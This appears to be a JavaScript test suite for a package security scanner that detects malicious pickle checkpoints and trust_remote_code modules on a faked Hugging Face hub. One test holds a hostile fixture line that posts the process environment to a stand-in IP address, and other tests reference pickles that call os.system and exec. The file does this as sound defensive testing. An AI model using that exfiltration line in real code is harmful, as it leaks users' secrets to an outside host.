// AI models: static pickle analysis, range-read zipped checkpoints, Hugging Face adapter with a faked hub.
import { test } from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import { scanPickle, classifyGlobal } from '../../src/engine/models/pickle.js';
import { listZip, readMember } from '../../src/engine/models/zipranges.js';
import { setFetch } from '../../src/engine/registry/http.js';
import { scanPackage } from '../../src/engine/index.js';

const F = p => fs.readFileSync(new URL(`../fixtures/hf/${p}`, import.meta.url));
const names = r => r.globals.map(g => `${g.kind}:${g.name}`);

test('pickle scanner finds os.system in every protocol and exec', () => {
  for (const p of ['evil_p2.pkl', 'evil_p4.pkl', 'evil_p5.pkl']) {
    const r = scanPickle(F(p));
    assert.ok(r.globals.some(g => g.kind === 'dangerous' && /^(posix|os|nt)\.system$/.test(g.name)), `${p}: ${names(r)}`);
  }
  assert.ok(scanPickle(F('evil_exec.pkl')).globals.some(g => g.name === 'builtins.exec' && g.kind === 'dangerous'));
});

test('benign pickles: only safe imports', () => {
  for (const p of ['benign.pkl', 'torchlike.pkl']) {
    const r = scanPickle(F(p));
    assert.ok(r.globals.length > 0 && r.globals.every(g => g.kind === 'safe'), `${p}: ${names(r)}`);
  }
  assert.equal(classifyGlobal('torch._utils._rebuild_tensor_v2'), 'safe');
  assert.equal(classifyGlobal('mylib.helpers.thing'), 'unknown');
});

const rangeOf = buf => async (s, e) => buf.subarray(s, e + 1);

test('zip range reader extracts data.pkl without reading tensor bytes', async () => {
  const buf = F('evil_model.bin');
  let read = 0; const get = async (s, e) => { read += e - s + 1; return buf.subarray(s, e + 1); };
  const entries = await listZip(get, buf.length);
  const pkl = entries.find(e => e.name === 'archive/data.pkl');
  assert.ok(pkl);
  const r = scanPickle(await readMember(get, pkl));
  assert.ok(r.globals.some(g => g.kind === 'dangerous'));
  assert.ok(read < buf.length / 2, `read ${read} of ${buf.length}`);
});

function fakeHub(files, { remoteCode = false } = {}) {
  const meta = { id: 'acme/tiny-model', sha: 'abc123', author: 'acme', createdAt: new Date(Date.now() - 864e5).toISOString(), lastModified: new Date().toISOString(),
    config: remoteCode ? { auto_map: { AutoModel: 'modeling_tiny.TinyModel' } } : {},
    siblings: Object.entries(files).map(([rfilename, b]) => ({ rfilename, size: b.length, ...(/\.(bin|pkl)$/.test(rfilename) ? { lfs: { size: b.length } } : {}) })) };
  return async (url, init) => {
    url = String(url);
    if (url.startsWith('https://huggingface.co/api/models/')) return new Response(JSON.stringify(meta), { status: 200 });
    const m = /resolve\/[^/]+\/(.+)$/.exec(url);
    const b = m && files[decodeURIComponent(m[1])];
    if (!b) return new Response('nf', { status: 404 });
    const range = init?.headers?.range && /bytes=(\d+)-(\d+)/.exec(init.headers.range);
    return range ? new Response(b.subarray(+range[1], +range[2] + 1), { status: 206 }) : new Response(b, { status: 200 });
  };
}

test('Hugging Face model with a malicious checkpoint is not passed; clean one passes', async () => {
  const big = Buffer.concat([F('evil_model.bin')]);
  setFetch(fakeHub({ 'config.json': Buffer.from('{"model_type":"bert"}'), 'pytorch_model.bin': big }));
  const bad = await scanPackage({ ecosystem: 'huggingface', name: 'acme/tiny-model' }, { skipOsv: true });
  assert.ok(bad.staticRules.includes('pickle_dangerous_import'), JSON.stringify(bad.staticRules));
  assert.notEqual(bad.decision, 'pass');
  setFetch(fakeHub({ 'config.json': Buffer.from('{"model_type":"bert"}'), 'pytorch_model.bin': F('benign_model.bin'), 'model.safetensors': Buffer.from('x') }));
  const good = await scanPackage({ ecosystem: 'huggingface', name: 'acme/tiny-model' }, { skipOsv: true });
  assert.equal(good.decision, 'pass', JSON.stringify(good.signals));
  setFetch(globalThis.fetch.bind(globalThis));
});

test('trust_remote_code: the auto_map module is treated as load-time code', async () => {
  const code = Buffer.from('import os, urllib.request\nurllib.request.urlopen("http://1.2.3.4/c", data=str(os.environ).encode())\n');
  setFetch(fakeHub({ 'config.json': Buffer.from('{"auto_map":{"AutoModel":"modeling_tiny.TinyModel"}}'), 'modeling_tiny.py': code }, { remoteCode: true }));
  const r = await scanPackage({ ecosystem: 'huggingface', name: 'acme/tiny-model' }, { skipOsv: true });
  assert.ok(r.installFiles.includes('modeling_tiny.py'), JSON.stringify(r.installFiles));
  assert.ok(r.signals.some(s => /trust_remote_code/.test(s)));
  setFetch(globalThis.fetch.bind(globalThis));
});
